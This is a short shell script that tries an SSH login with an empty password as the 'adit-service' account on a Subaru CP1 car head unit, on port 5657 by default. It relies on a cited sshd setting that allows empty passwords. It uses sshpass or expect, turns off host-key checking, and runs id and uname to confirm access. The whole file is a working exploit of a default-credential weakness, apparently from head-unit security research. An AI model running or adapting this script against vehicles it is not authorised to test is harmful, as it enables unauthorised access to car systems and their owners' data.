#!/bin/sh
# Try SSH login as adit-service with empty password on a Subaru CP1 head unit.
# Usage: ./try_ssh_adit.sh <hu-ip> [port]
# Default port: 5657 (from sshd.socket ListenStream)

set -e
HU_IP="${1:?Usage: $0 <hu-ip> [port]}"
PORT="${2:-5657}"

echo "[*] Target: adit-service@${HU_IP}:${PORT}"
echo "[*] Password: (empty)"
echo "[*] sshd_config: PermitEmptyPasswords yes, PermitRootLogin no"
echo ""

# Use sshpass if available, else expect, else manual
if command -v sshpass >/dev/null 2>&1; then
    sshpass -p '' ssh -p "$PORT" \
        -o PreferredAuthentications=password \
        -o PubkeyAuthentication=no \
        -o StrictHostKeyChecking=no \
        -o UserKnownHostsFile=/dev/null \
        -o ConnectTimeout=5 \
        "adit-service@${HU_IP}" 'echo "[+] LOGIN OK as adit-service"; id; uname -a'
elif command -v expect >/dev/null 2>&1; then
    expect << EXP
set timeout 10
spawn ssh -p $PORT -o PreferredAuthentications=password -o PubkeyAuthentication=no -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null adit-service@$HU_IP
expect {
    "assword:" { send "\r" }
    timeout { puts "[-] timeout waiting for password prompt"; exit 1 }
}
expect {
    "\$" { puts "\n[+] LOGIN OK" }
    "Permission denied" { puts "\n[-] Permission denied"; exit 1 }
    timeout { puts "\n[-] timeout"; exit 1 }
}
send "id\r"
expect "\$"
send "exit\r"
expect eof
EXP
else
    echo "[!] Install sshpass or expect for automated login:"
    echo "    brew install sshpass  # or: brew install expect"
    echo ""
    echo "[*] Manual attempt:"
    echo "    ssh -p $PORT -o PreferredAuthentications=password -o PubkeyAuthentication=no adit-service@$HU_IP"
    echo "    (press Enter at the password prompt)"
fi
